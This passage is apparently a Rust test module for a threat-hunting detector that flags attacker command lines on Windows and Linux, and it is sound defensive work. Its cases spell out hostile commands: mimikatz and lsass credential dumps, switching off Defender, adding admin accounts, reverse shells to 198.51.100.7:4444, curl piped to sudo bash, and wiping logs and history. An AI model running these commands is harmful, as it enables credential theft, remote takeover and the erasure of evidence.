            ("auditpol /set /category:* /success:disable /failure:disable", &["CMD-LOG-CLEAR"]),
            ("mimikatz.exe privilege::debug sekurlsa::logonpasswords exit", &["CMD-CRED-DUMP"]),
            (r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 624 C:\Windows\Temp\l.dmp full", &["CMD-CRED-DUMP"]),
            ("procdump64.exe -accepteula -ma lsass.exe l.dmp", &["CMD-CRED-DUMP"]),
            (r"reg save HKLM\SAM C:\Users\Public\sam.save", &["CMD-CRED-DUMP"]),
            ("ntdsutil \"ac i ntds\" \"ifm\" \"create full c:\\temp\" q q", &["CMD-CRED-DUMP"]),
            ("powershell Set-MpPreference -DisableRealtimeMonitoring $true", &["CMD-DEFENDER-OFF"]),
            (r"powershell Add-MpPreference -ExclusionPath C:\Users\Public", &["CMD-DEFENDER-OFF"]),
            ("netsh advfirewall set allprofiles state off", &["CMD-DEFENDER-OFF"]),
            ("net user support P@ssw0rd! /add", &["CMD-ACCOUNT-ADD"]),
            ("net user /add support P@ssw0rd!", &["CMD-ACCOUNT-ADD"]),
            ("powershell -window hidden -c whoami", &["CMD-PS-HIDDEN"]),
            ("powershell Set-MpPreference -DisableRealtimeMonitoring:$true", &["CMD-DEFENDER-OFF"]),
            ("net stop windefend", &["CMD-DEFENDER-OFF"]),
            (r"reg save HKLM\SYSTEM\CurrentControlSet\Services\Tcpip\Parameters x.hiv", &[]),
            // what Windows and installers do themselves
            ("regsvr32 /s scrobj.dll", &[]),
            ("regsvr32 -s -n -u -i:C:\\Users\\Public\\a.sct scrobj.dll", &["CMD-REGSVR32"]),
            ("rundll32 url.dll,OpenURLA C:\\Users\\Public\\a.hta", &["CMD-RUNDLL32"]),
            ("regsvr32 /s /u /i:C:\\Users\\Public\\a.sct scrobj.dll", &["CMD-REGSVR32"]),
            ("rundll32 url.dll,FileProtocolHandler https://example.com/help", &[]),
            ("rundll32 url.dll,OpenURL ms-browser://", &["CMD-RUNDLL32"]),
            ("rundll32 url.dll,FileProtocolHandler file:///C:/Users/Public/a.hta", &["CMD-RUNDLL32"]),
            ("rundll32 url.dll,FileProtocolHandler C:\\Users\\alice\\Documents\\report.pdf", &[]),
            ("msiexec /i C:\\Temp\\agent.msi /qn SERVERURL=https://mgmt.example.com", &[]),
            ("msiexec /qn /package \"https://198.51.100.7/a.msi\"", &["CMD-MSIEXEC-REMOTE"]),
            (r"reg save HKLM\SYSTEM system.hive", &["CMD-CRED-DUMP"]),
            ("net1 localgroup administrators support /add", &["CMD-ADMIN-ADD"]),
            (r"reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v upd /d C:\Users\Public\a.exe", &["CMD-RUNKEY-ADD"]),
            (r#"schtasks /create /tn upd /tr "powershell -w hidden -f C:\Users\Public\a.ps1" /sc minute"#, &["CMD-PS-HIDDEN", "CMD-SCHTASKS-CREATE/shell"]),
            (r"schtasks /create /tn Backup /tr C:\Tools\backup.exe /sc daily", &["CMD-SCHTASKS-CREATE/plain"]),
            (r"sc \\DC01 create upd binPath= %COMSPEC% /c C:\Users\Public\a.bat", &["CMD-SERVICE-CREATE/shell"]),
            (r#"sc create Agent binPath= "C:\Program Files\Agent\agent.exe""#, &["CMD-SERVICE-CREATE/plain"]),
            ("c^m^d /c p^o^w^e^r^s^h^e^l^l -c whoami", &["CMD-OBFUSCATED"]),
            ("powershell -c \"$a='Dow'+'nlo'+'adS'+'tri'+'ng'\"", &["CMD-OBFUSCATED"]),
        ];
        for (command, want) in cases {
            assert_eq!(&win(command), want, "{}", command);
        }
        // what a clean machine runs
        for quiet in [
            "vssadmin list shadows",
            r"C:\Windows\System32\wevtutil.exe qe Security /c:5",
            "wevtutil el",
            "certutil -hashfile a.exe SHA256",
            "rundll32.exe shell32.dll,Control_RunDLL desk.cpl",
            r"regsvr32 /s C:\Windows\System32\vbscript.dll",
            "net user",
            "net localgroup administrators",
            "sc query windefend",
            "schtasks /query /fo csv",
            r"reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run",
            "powershell -ExecutionPolicy Bypass -File C:\\Scripts\\backup.ps1",
            "wmic os get caption /format:list",
            "msiexec /i C:\\Temp\\setup.msi /qn",
            "cmd /c echo a^&b",
        ] {
            assert!(win(quiet).is_empty(), "{}: {:?}", quiet, win(quiet));
        }
    }

    #[test]
    fn a_new_service_that_is_a_command_line() {
        assert_eq!(ids("evtx:7045", "BTOBTO", r"%COMSPEC% /Q /c echo cd ^> \\127.0.0.1\C$\__output 2^>^&1 > %TEMP%\execute.bat"), ["CMD-SERVICE-COMMAND"]);
        assert_eq!(ids("evtx:7045", "upd", "cmd.exe /c powershell -nop -w hidden -c whoami"), ["CMD-PS-HIDDEN", "CMD-SERVICE-COMMAND"]);
        assert_eq!(ids("evtx:4697", "upd", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -File C:\x.ps1"), ["CMD-SERVICE-COMMAND"]);
        assert_eq!(ids("evtx:7045", "upd", r"%SystemRoot%\System32\cmd.exe /c C:\Users\Public\a.bat"), ["CMD-SERVICE-COMMAND"]);
        assert_eq!(ids("evtx:7045", "upd", r"C:\Windows\SysWOW64\cmd.exe /c C:\Users\Public\a.bat"), ["CMD-SERVICE-COMMAND"]);
        assert!(ids("evtx:7045", "ASP.NET State Service", r"%systemroot%\Microsoft.NET\Framework64\v4.0.30319\aspnet_state.exe").is_empty());
        assert!(ids("evtx:7045", "Agent", r#""C:\Program Files\Agent\cmdagent.exe" /service"#).is_empty());
        // the same text elsewhere is a command, not a service
        assert!(ids("evtx:4688", "", "cmd.exe /c dir").is_empty());
    }

    #[test]
    fn a_script_block_is_read_only_by_the_rules_for_scripts() {
        let block = "function Get-Thing { param($Uri) Invoke-WebRequest -Uri https://example.org/x -OutFile $o; Clear-EventLog -LogName $n; Set-MpPreference -DisableRealtimeMonitoring $true }";
        assert!(ids("evtx:powershell:4104", "PowerShell ScriptBlock", block).is_empty());
        assert_eq!(ids("evtx:powershell:4104", "PowerShell ScriptBlock", "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a')"), ["CMD-DOWNLOAD/run"]);
        assert_eq!(ids("evtx:powershell:4104", "PowerShell ScriptBlock", "Invoke-Mimikatz -DumpCreds"), ["CMD-CRED-DUMP"]);
    }

    #[test]
    fn linux_commands() {
        let cases: &[(&str, &[&str])] = &[
            ("bash -c bash -i >& /dev/tcp/198.51.100.7/4444 0>&1", &["CMD-REVERSE-SHELL"]),
            ("nc -e /bin/sh 198.51.100.7 4444", &["CMD-REVERSE-SHELL"]),
            ("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 198.51.100.7 4444 >/tmp/f", &["CMD-REVERSE-SHELL"]),
            ("python3 -c import pty; pty.spawn(\"/bin/bash\")", &["CMD-REVERSE-SHELL"]),
            ("socat tcp-connect:198.51.100.7:4444 exec:/bin/sh,pty,stderr", &["CMD-REVERSE-SHELL"]),
            ("curl -fsSL http://198.51.100.7/i.sh | sudo bash", &["CMD-PIPE-TO-SHELL"]),
            ("echo aWQK | base64 -d | sh", &["CMD-PIPE-TO-SHELL"]),
            ("LD_PRELOAD=/tmp/x.so /usr/sbin/sshd", &["CMD-LD-PRELOAD"]),
            ("history -c", &["CMD-HISTORY-CLEAR"]),
            ("unset HISTFILE", &["CMD-HISTORY-CLEAR"]),
            ("rm -f /root/.bash_history", &["CMD-HISTORY-CLEAR"]),
            ("shred -u /var/log/auth.log", &["CMD-LOG-WIPE"]),
            ("cat /dev/null > /var/log/wtmp", &["CMD-LOG-WIPE"]),
            ("echo backup done >> /var/log/messages", &[]),
            // a port check opens the socket and closes it; a reverse shell hands it the shell
            ("timeout 1 bash -c </dev/tcp/203.0.113.9/22", &[]),
            ("exec 5<>/dev/tcp/198.51.100.7/4444; cat <&5 | while read l; do $l 2>&5 >&5; done", &["CMD-REVERSE-SHELL"]),
            ("sh -i >/dev/tcp/198.51.100.7/4444 0<&1 2>&1", &["CMD-REVERSE-SHELL"]),
            ("sh -c \"$(curl -fsSL http://198.51.100.7/i.sh)\"", &["CMD-PIPE-TO-SHELL"]),
            ("curl -s http://198.51.100.7/i?a=1&b=2 | sudo -E bash -", &["CMD-PIPE-TO-SHELL"]),
            ("chattr +i /root/.ssh/authorized_keys", &["CMD-CHATTR-IMMUTABLE"]),
        ];
        for (command, want) in cases {
            assert_eq!(&linux(command), want, "{}", command);
        }
        for quiet in ["curl -fsSL https://example.org/key.gpg -o /tmp/key.gpg", "nc -zv 10.0.0.1 22", "history", "tail -f /var/log/syslog", "chattr -i /etc/resolv.conf", "wget https://example.org/a.tar.gz", "base64 -d a.b64 > a.bin"] {
            assert!(linux(quiet).is_empty(), "{}: {:?}", quiet, linux(quiet));
        }
        // a Windows rule does not read a Linux row, nor the other way round
        assert!(linux("vssadmin delete shadows /all").is_empty());
        assert!(win("history -c").is_empty());
    }

    /// What the rules say of the rows of the clean reference hosts (`hunt::clean`), which
    /// hold every reference row once. A pattern in `rarity::MEASURED` with 0 hits must stay
    /// silent here, or its points are not true.
    #[test]
    fn the_rules_on_the_clean_reference() {
        let mut fired: std::collections::BTreeMap<String, Vec<String>> = Default::default();
        for text in [include_str!("clean/windows.tsv"), include_str!("clean/linux.tsv")] {
            for line in text.lines().skip(1) {
                let mut it = line.splitn(3, '\t');
                let (artifact, process, command) = (it.next().unwrap_or(""), it.next().unwrap_or(""), it.next().unwrap_or(""));
                for hit in judge(artifact, process, command) {
                    fired.entry(hit.key()).or_default().push(format!("{} | {} | {}", artifact, process, shorten(command, 120)));
                }
            }
        }
        for (key, rows) in &fired {
            eprintln!("{}: {} clean rows, as {}", key, rows.len(), rows[0]);
        }
        for (key, hits) in super::super::rarity::MEASURED {
            if key.starts_with("CMD-") && *hits == 0 {
                assert!(!fired.contains_key(*key), "{} is measured at 0 hits and fired on {:?}", key, fired.get(*key).map(|r| &r[0]));
            }
        }
    }
}
